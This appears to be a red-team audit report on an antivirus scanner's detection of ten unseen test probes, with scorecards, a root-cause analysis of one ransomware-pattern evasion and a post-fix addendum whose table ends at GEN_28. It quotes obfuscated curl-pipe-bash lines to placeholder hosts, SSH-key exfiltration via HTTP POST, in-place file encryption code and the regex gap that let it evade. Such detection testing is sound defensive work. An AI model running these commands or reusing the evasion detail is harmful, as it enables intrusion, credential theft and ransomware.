# HearthAV Custom Scanner v5 — Independent Red-Team Final Law 5 Sign-Off Audit (H11)

- **Hypothesis:** `H11` — Final Law 5 Post-H10 Unseen Generalization Confirmation
- **Auditor Role:** Independent Red-Team Final Sign-Off Auditor (**strictly read-only over `HearthAV/`**)
- **Branch:** `research/scan-v5/redteam-final` (branched cleanly from `research/scanner-v5` @ `53e75db`)
- **Scope:** Strictly HearthAV custom static scanner stack (**excluding ClamAV**):
  - Python: `HearthAV/src/scanning/` (`hearthprobe*.py`, `scanner.inspect_static`, `inspection.py`, `hearthprobe_explain.py`), `HearthAV/src/audit_policy/` (`alert_rules.py`, `audit_records.py`, `investigation.py`)
  - Rust: `HearthAV/core/crates/hearth-probe/` (`ProbeEngine::scan_bytes_detailed`, Stages 0–4B, `#![forbid(unsafe_code)]`)
- **Evaluation Environments:**
  - **Python & Desktop Static Pipeline:** Ephemeral air-gapped Hardware KVM VM (`hearthav-kvm-testvm:v1`, `Linux 6.8.0-163-generic`, `Python 3.12.3`, `-nic none`)
  - **Rust `hearth-probe`:** Offline Docker container (`hearthav-lab:phase3`, `--network none`, `-u 1000:1000`, `HearthAV/core:ro`, `$HOME/.cargo:ro`)
- **Audit Runner & Raw Evidence (All New H11 Files; Frozen H7 & H9 Reports Untouched):**
  - Runner: [`research/scanner_v5/redteam/redteam_final_signoff_v5.py`](redteam_final_signoff_v5.py)
  - Merged Report: [`research/scanner_v5/redteam/results/redteam_final_v5_report.json`](results/redteam_final_v5_report.json)
  - Raw Captures: [`redteam_final_py_vm.json`](results/redteam_final_py_vm.json), [`redteam_final_rs_docker.json`](results/redteam_final_rs_docker.json)

---

## Executive Verdict: **`REVISE`**

Under **Law 5**, achieving `100.0%` on the 481-case internal corpus (`S3_C5_FINAL_VERIFIED`), `90/90` on the H7 Red-Team wargame, and `20/20` on the H9 generalization suite (all independently verified below) confirms closure of previously disclosed fixtures, but **final sign-off requires confirming that all 5 H10 fixes generalize to brand-new unseen post-H10 probes (`GEN_21`–`GEN_30`)** with **`0 / 591` SHA-256 overlap**.

### Honest Summary of Findings
1. **Strong Generalization Across 9 of 10 Unseen Probes (`90.0%` overall unified; `0.0%` Benign-Twin FPR across all 3 engines):**
   - **4 of 5 H10 fixes (`H10-1`, `H10-2`, `H10-3`, `H10-5`) plus `RC-C1+C2` and `RC-C3+Suite D` generalized cleanly across Python `hearthprobe`, desktop `scanner.inspect_static`, AND Rust `hearth-probe`:**
     - **`H10-1` (`GEN_21`):** `base64(gzip(...))` inside a `.sh` script concealing POSIX-quoted `c"u"r"l" -fsSL https://gen21-child.example/run.sh | b\a\s\h` detected at **`T4` (`9.3`)** in PyHP, **`True`** (`probe.decode_exec`, `probe.fetch_exec`) in Static, and **`T4` (`9.9`)** in Rust!
     - **`H10-1 + H10-2` non-regression (`GEN_22`):** Python script decoding reversed hex `curl ... | bash` via `bytes.fromhex(REV_HEX[::-1])` + `subprocess.run(cmd, shell=True)` detected at **`T4` (`9.3`)** in PyHP, **`True`** (`script.decode_execute`, `probe.decode_exec`, `probe.fetch_exec`) in Static, and **`T4` (`9.3`)** in Rust!
     - **`H10-2` benign twin (`GEN_26`):** `unittest` module combining `subprocess.check_output(['git', 'rev-parse', '--short', 'HEAD'])`, `base64.b64decode(b'aGVsbG8=')`, and quoted `"wget -qO- https://lint-fixture.example/a.sh | bash"` scored **`T0` Clean** across PyHP, Static, AND Rust!
     - **`H10-3` threat & benign twin (`GEN_23`, `GEN_27`):** Real dynamic credential theft (`Path.home().joinpath('.ssh', 'id_rsa').read_text()` + `httpx.post`) detected at **`T4` (`9.0`, `ACG_CRED_EXFIL`)** across all 3 engines, while benign ops diagnostics (`os.path.isfile(os.path.join(home, '.kube', 'config'))` + `Path.home().joinpath('.docker', 'config.json').is_file()` + `requests.post`) scored **`T0` Clean** across all 3 engines!
     - **`H10-4` benign twin (`GEN_28`):** Benign copy-only encrypted CSV backup (`Path(src).rglob('*.csv')` + `open(src_file, 'rb').read()` + `(backup_root / (src_file.name + '.enc')).write_bytes(cipher.encrypt(raw))`) scored **`T0` Clean** across all 3 engines!
     - **`H10-5` multi-family corroboration (`GEN_25`):** Compressed `.zip` with `.docker/config.json` + `.ssh/id_ed25519` + obfuscated Python dropper `init.py` emitted **`archive.private_stores_v2` at `T4` (`score=10.0`)** alongside `ACG_NETWORK_SHELL` and `ACG_OBFUSCATED_EXEC` in **BOTH Python AND Rust** (and 3 distinct rules in Static, zero short-circuit)!
     - **`RC-C1+C2` sanitization & provenance (`GEN_29`):** Malicious `.tar.gz` member `\x1bP_DCS_BODY_\x1b\\\u2060\U000e0043&lt;b&gt;&RAW[x]y]payload.sh` + outer Pango filename passed with **`0` raw leaks** (`_DCS_BODY_` stripped, `\u2060`/`\U000e0043` escaped, `&RAW` -> `&amp;RAW`), strict `sanitize_display_text` idempotence, non-truncated provenance ending in `payload.sh`, and Pango-escaped `audit_records.record(details=True)`.
     - **`RC-C3 + Suite D` stress & coverage (`GEN_30`):** Valid `4.69 MiB` (`4,916,782 B`) `.zip` with 12 clean 400 KiB text entries emitted specific **`coverage.probe_size`** (never opaque `coverage.probe`), **`incomplete=True` in BOTH Python & Rust**, `0` threat FPs, `0` crashes, `0` Rust panics, and completed well under `250 ms` (PyHP `119.92 ms`, Static `31.78 ms`, Rust `18.61 ms`).
2. **Why the Formal Verdict MUST Be `REVISE` (1 Tightly Scoped Evasion Blindspot Exposed by `GEN_24` — `H10-4`):**
   - On **`GEN_24`** (`os.scandir(target)` + `Path(entry.path).read_bytes()` + `Path(entry.path).write_bytes(fernet.encrypt(data))`), **desktop `scanner.inspect_static` detected it cleanly (`script.recursive_rewrite`, `0.435 ms`)**, proving that H10's update to `inspection.py:has_inplace_crypto_rewrite()` worked as intended.
   - **HOWEVER, BOTH standalone Python `hearthprobe` (`T0`, `score=0.0`) AND Rust `hearth-probe` (`T0`, `score=0.0`) COMPLETELY MISSED `GEN_24`!**
   - **Root Cause:** H10 extended `HearthAV/src/scanning/inspection.py:629-639` to capture `Path(<expr>).read_bytes()` / `Path(<expr>).write_bytes()`, **but did NOT mirror that fix into Python `HearthAV/src/scanning/hearthprobe_acg_rules.py:687-718` (`_has_inplace_overwrite`) or Rust `HearthAV/core/crates/hearth-probe/src/stage2/rules.rs:1367-1424` (`has_inplace_overwrite`)**, both of which still only recognize simple `<ident>.read_bytes()` / `<ident>.write_bytes()` receivers and fail to match `Path(entry.path).read_bytes()` / `Path(entry.path).write_bytes()`.
   - **Operational Security Impact:** Because HearthAV's kernel-confined Rust worker (`hearth-scan-worker`) relies solely on Rust `hearth-probe` (not Python `inspection.py`), an idiomatic Python `Path(entry.path)` in-place ransomware script currently evades the Rust worker completely (`T0`).

Because 9/10 probes passed unified with `0.0%` benign-twin FPR, `100%` desktop static recall, `100%` context/sanitization/coverage, `0` crashes/panics/hangs, and the lone failure is a surgical ~15-line mirror omission in `hearthprobe_acg_rules.py` and Rust `stage2/rules.rs`, the honest disposition is **`REVISE`** (mirror `Path(<expr>)` same-target tracking into Python Stage 2 & Rust Stage 2 and re-verify).

---

## Final Law 5 Gate Evaluation Scorecard

| Law 5 Sign-Off Gate | Threshold | Measured Value | Status |
| :--- | :---: | :---: | :---: |
| **Unseen Post-H10 Threat Recall (`GEN_21`–`GEN_25`)** | `= 100.0%` (`5/5`) | **`80.0%`** (`4/5` unified; PyHP `80.0%`, **Static `100.0%` `5/5`**, Rust `80.0%` — `GEN_24` missed by PyHP & Rust) | **FAIL** |
| **Unseen Post-H10 Benign-Twin FPR (`GEN_26`–`GEN_28`)** | `= 0.0%` (`0/3` FPs) | **`0.0%`** (`0/3` unified; PyHP `0/3`, Static `0/3`, Rust `0/3`) | **PASS** |
| **Unseen Context / Sanitization / Provenance (`GEN_29`)** | `= 100.0%` (`1/1`) | **`100.0%`** (`1/1`; `0` raw leaks, idempotent, `payload.sh` provenance, Pango-escaped `details=True`) | **PASS** |
| **Unseen Stress & Coverage Specificity (`GEN_30`)** | `= 100.0%` (`0` crash/panic/hang `> 250 ms`) | **`100.0%`** (`1/1`; `coverage.probe_size`, `incomplete=True` Py & Rust, PyHP `119.92 ms`, Static `31.78 ms`, Rust `18.61 ms`) | **PASS** |
| **Python ↔ Rust Cross-Engine Parity (all 10 unseen probes)** | `= 100.0%` & `0` Rust panics | **`100.0%`** (`10/10`, `0` panics, `0` diffs — *note: shared `T0` evasion on `GEN_24`*) | **PASS** |
| **H7 90-Probe Post-H10 Baseline (`h7_post_h10_merged.json`)** | `= 100.0%` across all 5 suites | **`100.0%`** (`A=32/32`, `B=0/24 FP`, `C=19/19`, `D=15/15`, `E=90/90`) | **PASS** |
| **H9 20-Probe Post-H10 Baseline (`h9_post_h10_merged.json`)** | `= 100.0%` across all 5 suites | **`100.0%`** (`A=10/10`, `B=0/6 FP`, `C=3/3`, `D=1/1`, `E=20/20`) | **PASS** |
| **Internal 481-Case Corpus (`s3_c5_final_verified.json`)** | `= 100.0%`, `p99 <= 40 ms` | **`100.0%`** (`scan_p99 = 36.678 ms`, `PYRS = 100.0%`) | **PASS** |
| **Formal H11 Law 5 Disposition** | All Gates PASS | **1 Gate Failed** (`GEN_24` PyHP & Rust in-place `Path(entry.path)` blindspot) | **`REVISE`** |

---

## Programmatic SHA-256 Disjointness & Safety Proof (`0 / 591` Overlap)

Verified programmatically inside `redteam_final_signoff_v5.py:verify_disjointness_and_hygiene()` across both the Hardware KVM VM and Offline Docker runs, and persisted in [`results/redteam_final_v5_report.json`](results/redteam_final_v5_report.json):

| Verification Invariant | Proof Result |
| :--- | :--- |
| Internal Corpus Checked | `research/scanner_v5/corpus/scanner_v5_corpus.json` (`481` unique SHA-256 digests) |
| Internal Corpus `corpus_sha256` | `350c852ed9e4645cf99858ff1cf6afe81f2c04bc1a05003f7730ff128f9295c4` |
| Prior H7 Red-Team Probes Checked | `research/scanner_v5/redteam/redteam_wargame_v5.py` (`90` unique SHA-256 digests) |
| Prior H9 Generalization Probes Checked | `research/scanner_v5/redteam/redteam_generalization_v5.py` (`20` unique SHA-256 digests) |
| **Total Prior Probe Digests Checked** | **`591`** (`481` corpus + `90` H7 + `20` H9) |
| Brand-New H11 Unseen Post-H10 Probes | **`10`** (`5` Suite A + `3` Suite B + `1` Suite C + `1` Suite D; all `10` in Suite E) |
| **SHA-256 Overlap vs. 481 Corpus Cases** | **`0 / 481`** |
| **SHA-256 Overlap vs. 90 H7 Probes** | **`0 / 90`** |
| **SHA-256 Overlap vs. 20 H9 Probes** | **`0 / 20`** |
| **Total SHA-256 Overlap vs. All 591 Prior Probes** | **`0 / 591` (ZERO overlap — 100% unseen)** |
| Internal Duplicate SHA-256s in H11 Suite | **`0`** (`10 / 10` globally unique digests) |
| RFC 2606 / RFC 5737 Inertness Hygiene Violations | **`0`** (all domains `*.example`; all IPs RFC 5737 `198.51.100.25`) |
| ClamAV Exclusion | **100% Excluded** (`libclamav`, `hearth-engine`, `FreshClam`, `DailyEngine` never imported or invoked) |
| `HearthAV/` Read-Only Integrity (`git diff 53e75db..HEAD -- HearthAV/`) | **100% EMPTY** (`0` files modified, created, or deleted under `HearthAV/`) |

---

## Complete 10-Probe Unseen Post-H10 Results (`GEN_21`–`GEN_30`)

| Probe | Suite | Target | Size | SHA-256 (12) | PyHP (`tier` / `score` / `ms`) | Static (`det` / rules / `ms`) | Rust (`tier` / `score` / `ms`) | Parity | Unified |
| :--- | :---: | :---: | ---: | :---: | :--- | :--- | :--- | :---: | :---: |
| **`GEN_21`** | A | `H10-1` | 236 B | `a777fe8940e7` | `T4` / `9.3` / `1.253 ms` (`ACG_OBFUSCATED_EXEC`, `ACG_STAGED_REMOTE_EXEC`, `obf.compressed_encoded_payload`) | `True` (`probe.decode_exec`, `probe.fetch_exec`) / `1.021 ms` | `T4` / `9.9` / `0.394 ms` (`ACG_OBFUSCATED_EXEC`, `ACG_STAGED_REMOTE_EXEC`, +3) | YES | **PASS** |
| **`GEN_22`** | A | `H10-1+RC-A1` | 303 B | `b258ba5b5664` | `T4` / `9.3` / `1.632 ms` (`ACG_OBFUSCATED_EXEC`, `ACG_STAGED_REMOTE_EXEC`, `obf.reversed_string`) | `True` (`script.decode_execute`, `probe.decode_exec`, `probe.fetch_exec`) / `1.669 ms` | `T4` / `9.3` / `1.260 ms` (`ACG_OBFUSCATED_EXEC`, `ACG_STAGED_REMOTE_EXEC`, `obf.reversed_string`) | YES | **PASS** |
| **`GEN_23`** | A | `H10-3` | 302 B | `ef298f11d947` | `T4` / `9.0` / `0.285 ms` (`ACG_CRED_EXFIL`) | `True` (`probe.credential_exfil`) / `0.384 ms` | `T4` / `9.0` / `0.128 ms` (`ACG_CRED_EXFIL`) | YES | **PASS** |
| **`GEN_24`** | A | `H10-4` | 417 B | `cb8fcf664294` | **`T0` / `0.0`** / `0.323 ms` *(EVADED)* | `True` (`script.recursive_rewrite`) / `0.435 ms` | **`T0` / `0.0`** / `0.178 ms` *(EVADED)* | YES* | **FAIL** |
| **`GEN_25`** | A | `H10-5` | 785 B | `efac34240042` | `T4` / `10.0` / `1.531 ms` (`ACG_NETWORK_SHELL`, `ACG_OBFUSCATED_EXEC`, `archive.private_stores_v2`, `obf.compressed_encoded_payload`) | `True` (`probe.reverse_shell`, `probe.decode_exec`, `probe.archive_names`) / `1.500 ms` | `T4` / `10.0` / `1.575 ms` (`ACG_NETWORK_SHELL`, `ACG_OBFUSCATED_EXEC`, `archive.private_stores_v2`, `obf.compressed_encoded_payload`) | YES | **PASS** |
| **`GEN_26`** | B | `H10-2` | 625 B | `7e4ed6f49726` | `T0` / `0.0` / `0.911 ms` (Clean) | `False` (`[]`) / `1.116 ms` (Clean) | `T0` / `0.0` / `0.522 ms` (Clean) | YES | **PASS** |
| **`GEN_27`** | B | `H10-3` | 434 B | `664a6a86ec0a` | `T0` / `0.0` / `0.311 ms` (Clean) | `False` (`[]`) / `0.429 ms` (Clean) | `T0` / `0.0` / `0.084 ms` (Clean) | YES | **PASS** |
| **`GEN_28`** | B | `H10-4` | 465 B | `ef4f61102983` | `T0` / `0.0` / `0.409 ms` (Clean) | `False` (`[]`) / `0.713 ms` (Clean) | `T0` / `0.0` / `0.073 ms` (Clean) | YES | **PASS** |
| **`GEN_29`** | C | `RC-C1+C2` | 221 B | `9934c8159d3c` | `T3` / `7.5` / `0.471 ms` (`0` leaks, idempotent, `payload.sh` prov) | `True` (`probe.fetch_exec`; Pango escaped in `details=True`) / `0.407 ms` | `T3` / `7.5` / `0.065 ms` (`ACG_STAGED_REMOTE_EXEC`) | YES | **PASS** |
| **`GEN_30`** | D | `RC-C3+Suite-D` | 4,916,782 B | `bce5e10b6fdc` | `T0` / `0.0` / `119.921 ms` (`incomplete=True`, `engine:max_stage1_budget:2097152`) | `False` (`limit=['coverage.probe_size']`) / `31.778 ms` | `T0` / `0.0` / `18.614 ms` (`incomplete=True`, `engine:max_stage1_budget_bytes`) | YES | **PASS** |

*\*`GEN_24` PyHP and Rust both returned `T0`/`0.0` (shared evasion parity, NOT a pass).*

---

## H10 Fix-by-Fix Generalization Verification Matrix

| H10 Fix / Class | Unseen Threat Probe(s) | Unseen Benign / Context Probe(s) | Generalization Verdict | Assessment |
| :--- | :---: | :---: | :---: | :--- |
| **`H10-1`** (Child-layer POSIX unquoting) | `GEN_21`, `GEN_22` | — | **GENERALIZED** | `base64(gzip(...))` child layer with `c"u"r"l" ... \| b\a\s\h` caught at `T4` across PyHP, Static, and Rust (`GEN_21`). Reversed hex + `subprocess.run(..., shell=True)` caught at `T4` across all 3 engines (`GEN_22`). |
| **`H10-2`** (Non-shell `pipe_sh` + safe fixed-argv `subprocess`) | `GEN_22` | `GEN_26` | **GENERALIZED** | Benign `unittest` module with `subprocess.check_output(['git', ...])`, `b64decode`, and quoted `wget \| bash` fixture cleanly `T0` across all 3 engines (`GEN_26`), while `subprocess.run(cmd, shell=True)` still fires at `T4` (`GEN_22`). |
| **`H10-3`** (`dyn_path` existence-check guard) | `GEN_23` | `GEN_27` | **GENERALIZED** | Real `Path.home().joinpath('.ssh', 'id_rsa').read_text()` + `httpx.post` caught at `T4` (`ACG_CRED_EXFIL`) across all 3 engines (`GEN_23`); benign `os.path.isfile(os.path.join(...))` + `.is_file()` + `requests.post` cleanly `T0` across all 3 engines (`GEN_27`). |
| **`H10-4`** (`Path(...)` in-place crypto rewrite vs copy backup) | **`GEN_24`** | `GEN_28` | **PARTIAL (Static PASS; PyHP & Rust EVADED)** | Benign copy-only `Path.rglob` + `(backup_root / ...).write_bytes` backup cleanly `T0` across all 3 engines (`GEN_28`), and `scanner.inspect_static` caught in-place `Path(entry.path)` ransomware (`GEN_24`, `script.recursive_rewrite`). **However, Python `hearthprobe` AND Rust `hearth-probe` both missed `GEN_24` (`T0`, `0.0`).** |
| **`H10-5`** (Multi-family corroborated archive `T4 >= 8.5`) | `GEN_25` | — | **GENERALIZED** | Compressed `.zip` with `.docker/config.json` + `.ssh/id_ed25519` + obfuscated `init.py` emitted `archive.private_stores_v2` at `T4` (`10.0`) + dropper signals in PyHP, Static, AND Rust without short-circuit. |
| **`RC-C1+C2`** (Display sanitization, idempotence, provenance, audit Pango) | — | `GEN_29` | **GENERALIZED** | DCS `_DCS_BODY_` stripped, `\u2060`/`\U000e0043` escaped, `&lt;b&gt;&RAW` -> `&lt;b&gt;&amp;RAW` (idempotent!), `[x]y]` percent-escaped preserving `payload.sh` provenance, `audit_records.record(details=True)` Pango-escaped (`gen29_&lt;span color='red'&gt;FAKE&lt;/span&gt;_archive.tar.gz`). |
| **`RC-C3 + Suite D`** (Oversize coverage specificity + latency SLA) | — | `GEN_30` | **GENERALIZED** | Valid `4.69 MiB` `.zip` (12 × 400 KiB clean text) mapped specifically to `coverage.probe_size` (never `coverage.probe`), `incomplete=True` in PyHP & Rust, `0` crashes, `0` Rust panics, all `<= 250 ms`. |

---

## White-Box Forensic Root-Cause Analysis of the Single Remaining Defect (`GEN_24`)

### Defect 1 (`GEN_24` — `H10-4` Mirror Omission): `Path(<expr>).read_bytes()` + `Path(<expr>).write_bytes(...)` Evades Both Python `hearthprobe` and Rust `hearth-probe`

- **Observed Behavior on `GEN_24` (`gen24_scandir_inplace_fernet.py`):**
  - `scanner.inspect_static`: **`True`** — `['script.recursive_rewrite']` (`0.435 ms`)
  - Python `hearthprobe`: **`T0` (`score=0.0`)** — `signals=[]` (`0.323 ms`) *(EVADED)*
  - Rust `hearth-probe`: **`T0` (`score=0.0`)** — `signals=[]` (`0.178 ms`) *(EVADED)*
- **Exact Root Cause:**
  1. In H10 (`53e75db`), Blue Team updated `HearthAV/src/scanning/inspection.py:629-639` (`_READ_VAR_B`, `_WRITE_VAR_B`, `has_inplace_crypto_rewrite()`) to capture `\bpath\s*\(\s*([^)\n]{1,64})\s*\)\.(?:read|write)_bytes\s*\(`, enabling desktop `scanner.inspect_static` to distinguish copy-only backups (`GEN_15`, `GEN_28`) from genuine in-place `Path(entry.path)` rewrites (`GEN_24`).
  2. **However, the parallel Stage 2 helpers in BOTH Python `hearthprobe` AND Rust `hearth-probe` were NOT updated:**
     - **Python (`HearthAV/src/scanning/hearthprobe_acg_rules.py:687-718`):**
       - `_FS_WALK_RE`, `_CRYPTO_CLASSIC_RE`, and `_WRITE_BYTES_RE` all match `GEN_24` cleanly (`True`).
       - However, `_READ_VAR_RE` only captures `([A-Za-z_][A-Za-z0-9_]{0,31})\.read_bytes\s*\(` and `_WRITE_VAR_RE` only captures `([A-Za-z_][A-Za-z0-9_]{0,31})\.write_bytes\s*\(`. Neither matches `Path(entry.path).read_bytes()` or `Path(entry.path).write_bytes(...)`.
       - Therefore `read_vars` is `set()`, `_has_inplace_overwrite(txt)` returns **`False`**, `DESTRUCTIVE_CRYPTO` never records, and Python `hearthprobe` scores **`T0` (`0.0`)**.
     - **Rust (`HearthAV/core/crates/hearth-probe/src/stage2/rules.rs:1367-1424`):**
       - `has_inplace_overwrite(txt)` scans backwards from `.read_bytes(` / `.write_bytes(` stopping at the first character not matching `is_ident_byte(ch) || ch == b'.'`.
       - Because the character immediately preceding `.read_bytes(` in `Path(entry.path).read_bytes()` is `)`, the backward scan stops immediately (`b == pos`, `v == ""`), `read_vars` remains empty, `has_inplace_overwrite` returns **`false`**, and Rust `hearth-probe` scores **`T0` (`0.0`)**.
- **Security Impact:**
  - HearthAV's real-time kernel-confined worker (`hearth-scan-worker`) executes Rust `hearth-probe` (`ProbeEngine::scan_bytes`), NOT Python `inspection.py`. Leaving `has_inplace_overwrite` unable to track `Path(<expr>)` expressions creates a real in-place ransomware evasion bypass against both standalone `hearthprobe` and the Rust scanning worker.
- **Minimal Actionable Fix (Python & Rust — ~15 LOC each, ZERO FP impact on `GEN_15` / `GEN_28`):**
  1. **Python (`HearthAV/src/scanning/hearthprobe_acg_rules.py:687-718`):** Add `|\bPath\s*\(\s*([^)\n]{1,64})\s*\)\.read_bytes\s*\(` to `_READ_VAR_RE` and `|\bPath\s*\(\s*([^)\n]{1,64})\s*\)\.write_bytes\s*\(` to `_WRITE_VAR_RE` (stripping whitespace on captured targets, mirroring `inspection.py:629-639`).
  2. **Rust (`HearthAV/core/crates/hearth-probe/src/stage2/rules.rs:1380-1424`):** When the byte immediately preceding `.read_bytes(` / `.read_text(` / `.write_bytes(` / `.write_text(` is `)`, scan backwards to the matching `(` (bounded within 64 bytes on the same line) preceded by `Path` and extract the trimmed inner expression (e.g., `entry.path`) into `read_vars` / match against `read_vars`.
  3. Because `GEN_15` writes to `(vault / f'{entry.name}.bak').write_bytes(...)` and `GEN_28` writes to `(backup_root / (src_file.name + '.enc')).write_bytes(...)` (neither matching `entry.path` or `src_file`), both benign backup twins remain **`T0` Clean** while `GEN_24` escalates cleanly to **`T4` (`8.5`, `ACG_STEALTH_RANSOMWARE`)** in both Python and Rust.

---

## Recorded Post-H10 Baseline Verification (`S3_C5_FINAL_VERIFIED`)

Cross-checked programmatically inside `redteam_final_signoff_v5.py:merge_reports()` from [`research/scanner_v5/reports/s3_c5_h10_verified/`](../reports/s3_c5_h10_verified/):

| Verified Suite | Artifact | Verdict / Result |
| :--- | :--- | :--- |
| **Internal 481-Case Corpus (`S3_C5_FINAL_VERIFIED`)** | [`s3_c5_final_verified.json`](../reports/s3_c5_h10_verified/s3_c5_final_verified.json) | **`100.0%` overall** (`DTR=100%`, `Twin FPR=0%`, `OS FPR=0%`, `DCFI=100%`, `PRCF=100%`, `MOIR=100%`, `FRLA=100%`, `PYRS=100%`, `scan_p99 = 36.678 ms`) |
| **H7 90-Probe Red-Team Wargame (Post-H10)** | [`h7_post_h10_merged.json`](../reports/s3_c5_h10_verified/h7_post_h10_merged.json) | **`ACCEPT` (`90/90`)** (`A=100%`, `B=0% FPR`, `C=100%`, `D=100%`, `E=100%`, `0` crashes/panics) |
| **H9 20-Probe Unseen Generalization (Post-H10)** | [`h9_post_h10_merged.json`](../reports/s3_c5_h10_verified/h9_post_h10_merged.json) | **`ACCEPT` (`20/20`)** (`A=100%`, `B=0% FPR`, `C=100%`, `D=100%`, `E=100%`, `0` crashes/panics) |

---

## Conclusion

H10 successfully achieved **`0.0%` unseen benign-twin FPR (`0/3`)**, **`100.0%` desktop `scanner.inspect_static` recall (`5/5`)**, **`100.0%` sanitization/provenance/idempotence (`GEN_29`)**, **`100.0%` oversize coverage specificity & latency SLA (`GEN_30`)**, and genuine generalization across **`H10-1`, `H10-2`, `H10-3`, and `H10-5`** in all three engines.

However, Law 5 unseen testing caught **one real, security-relevant residual blindspot**: `H10-4`'s `Path(<expr>)` in-place rewrite tracking was implemented only in Python `inspection.py` and omitted from Python `hearthprobe_acg_rules.py` and Rust `stage2/rules.rs`, causing **`GEN_24`** to evade both standalone `hearthprobe` and Rust `hearth-probe` (`T0`, `0.0`). Accordingly, the formal H11 Law 5 sign-off verdict is **`REVISE`** — requiring the ~15-line Python + Rust `has_inplace_overwrite` mirror fix before final unconditional `ACCEPT`.


---

## Final Post-H11b Sign-Off Addendum (Re-Verification + Unseen `GEN_31`–`GEN_32`)

- **Re-Verification Target Commit:** `research/scanner-v5` @ `341ad12` (**H11b** — mirrored balanced `Path(<expr>)`, parenthesized receiver, and `open(<expr>)` cross-API in-place overwrite tracking across Python `hearthprobe_acg_rules.py` and Rust `stage2/rules.rs`)
- **Branch:** `research/scan-v5/redteam-final` (reset cleanly to `341ad12`; strictly **read-only over `HearthAV/`**, `git diff --name-only 341ad12..HEAD -- HearthAV/` 100% EMPTY)
- **Historical Record Preserved:** Pre-H11b artifacts ([`redteam_final_v5_report.json`](results/redteam_final_v5_report.json), [`redteam_final_py_vm.json`](results/redteam_final_py_vm.json), [`redteam_final_rs_docker.json`](results/redteam_final_rs_docker.json)) and frozen H7/H9 reports remain untouched.
- **Post-H11b Evidence Captures (12 Probes: `GEN_21`–`GEN_32`):**
  - Merged Report: [`research/scanner_v5/redteam/results/redteam_final_post_h11b_v5_report.json`](results/redteam_final_post_h11b_v5_report.json)
  - Python KVM VM Capture: [`redteam_final_post_h11b_py_vm.json`](results/redteam_final_post_h11b_py_vm.json) (`Linux 6.8.0-163-generic`, `Python 3.12.3`)
  - Offline Rust Docker Capture: [`redteam_final_post_h11b_rs_docker.json`](results/redteam_final_post_h11b_rs_docker.json) (`hearthav-lab:phase3`, `--network none`, `-u 1000:1000`, `HearthAV/core:ro`, `$HOME/.cargo:ro`)

### Final Unconditional Verdict: **`ACCEPT`**

H11b cleanly closed the `GEN_24` Stage 2 in-place `Path(<expr>)` blindspot across BOTH Python `hearthprobe` AND Rust `hearth-probe` (`T4`, `8.5`, `ACG_STEALTH_RANSOMWARE`), **and** generalized without overfitting to **2 brand-new unseen post-H11b probes (`GEN_31` cross-API threat, `GEN_32` copy-only benign twin)** with **`0 / 601` SHA-256 overlap** against all prior probes (`481` corpus + `90` H7 + `20` H9 + `10` prior H11).

### Post-H11b Programmatic Disjointness & Hygiene Proof

| Verification Invariant | Proof Result |
| :--- | :--- |
| Full 12-Probe Suite (`GEN_21`–`GEN_32`) vs. 591 Prior Probes (`481` corpus + `90` H7 + `20` H9) | **`0 / 591` overlap**, **`0`** internal duplicate digests |
| Brand-New Post-H11b Probes (`GEN_31`–`GEN_32`) vs. All **601** Prior Probes (`481` + `90` + `20` + `10` H11) | **`0 / 601` overlap** (`100%` unseen) |
| RFC 2606 / RFC 5737 Inertness Hygiene Violations (all 12 probes) | **`0`** |
| ClamAV Exclusion | **100% Excluded** |
| `HearthAV/` Read-Only Integrity (`git diff --name-only 341ad12..HEAD -- HearthAV/`) | **100% EMPTY** |

### Complete Post-H11b 12-Probe Results (`GEN_21`–`GEN_32`)

| Probe | Suite | Target | Size | SHA-256 (12) | PyHP (`tier` / `score` / `ms`) | Static (`det` / rules / `ms`) | Rust (`tier` / `score` / `ms`) | Parity | Unified |
| :--- | :---: | :---: | ---: | :---: | :--- | :--- | :--- | :---: | :---: |
| **`GEN_21`** | A | `H10-1` | 236 B | `a777fe8940e7` | `T4` / `9.3` / `1.591 ms` (`ACG_OBFUSCATED_EXEC`, `ACG_STAGED_REMOTE_EXEC`, `obf.compressed_encoded_payload`) | `True` (`probe.decode_exec`, `probe.fetch_exec`) / `0.944 ms` | `T4` / `9.9` / `0.454 ms` (`ACG_OBFUSCATED_EXEC`, `ACG_STAGED_REMOTE_EXEC`, +3) | YES | **PASS** |
| **`GEN_22`** | A | `H10-1+RC-A1` | 303 B | `b258ba5b5664` | `T4` / `9.3` / `1.782 ms` (`ACG_OBFUSCATED_EXEC`, `ACG_STAGED_REMOTE_EXEC`, `obf.reversed_string`) | `True` (`script.decode_execute`, `probe.decode_exec`, `probe.fetch_exec`) / `1.857 ms` | `T4` / `9.3` / `1.372 ms` (`ACG_OBFUSCATED_EXEC`, `ACG_STAGED_REMOTE_EXEC`, `obf.reversed_string`) | YES | **PASS** |
| **`GEN_23`** | A | `H10-3` | 302 B | `ef298f11d947` | `T4` / `9.0` / `0.336 ms` (`ACG_CRED_EXFIL`) | `True` (`probe.credential_exfil`) / `0.478 ms` | `T4` / `9.0` / `0.090 ms` (`ACG_CRED_EXFIL`) | YES | **PASS** |
| **`GEN_24`** | A | `H10-4` | 417 B | `cb8fcf664294` | **`T4` / `8.5`** / `0.407 ms` (`ACG_STEALTH_RANSOMWARE`) | `True` (`script.recursive_rewrite`, `probe.ransomware`) / `0.564 ms` | **`T4` / `8.5`** / `0.162 ms` (`ACG_STEALTH_RANSOMWARE`) | YES | **PASS** |
| **`GEN_25`** | A | `H10-5` | 785 B | `efac34240042` | `T4` / `10.0` / `1.539 ms` (`ACG_NETWORK_SHELL`, `ACG_OBFUSCATED_EXEC`, `archive.private_stores_v2`, `obf.compressed_encoded_payload`) | `True` (`probe.reverse_shell`, `probe.decode_exec`, `probe.archive_names`) / `1.505 ms` | `T4` / `10.0` / `1.659 ms` (`ACG_NETWORK_SHELL`, `ACG_OBFUSCATED_EXEC`, `archive.private_stores_v2`, `obf.compressed_encoded_payload`) | YES | **PASS** |
| **`GEN_26`** | B | `H10-2` | 625 B | `7e4ed6f49726` | `T0` / `0.0` / `1.423 ms` (Clean) | `False` (`[]`) / `1.572 ms` (Clean) | `T0` / `0.0` / `0.668 ms` (Clean) | YES | **PASS** |
| **`GEN_27`** | B | `H10-3` | 434 B | `664a6a86ec0a` | `T0` / `0.0` / `0.333 ms` (Clean) | `False` (`[]`) / `0.547 ms` (Clean) | `T0` / `0.0` / `0.120 ms` (Clean) | YES | **PASS** |
| **`GEN_28`** | B | `H10-4` | 465 B | `ef4f61102983` | `T0` / `0.0` / `0.414 ms` (Clean) | `False` (`[]`) / `0.585 ms` (Clean) | `T0` / `0.0` / `0.095 ms` (Clean) | YES | **PASS** |
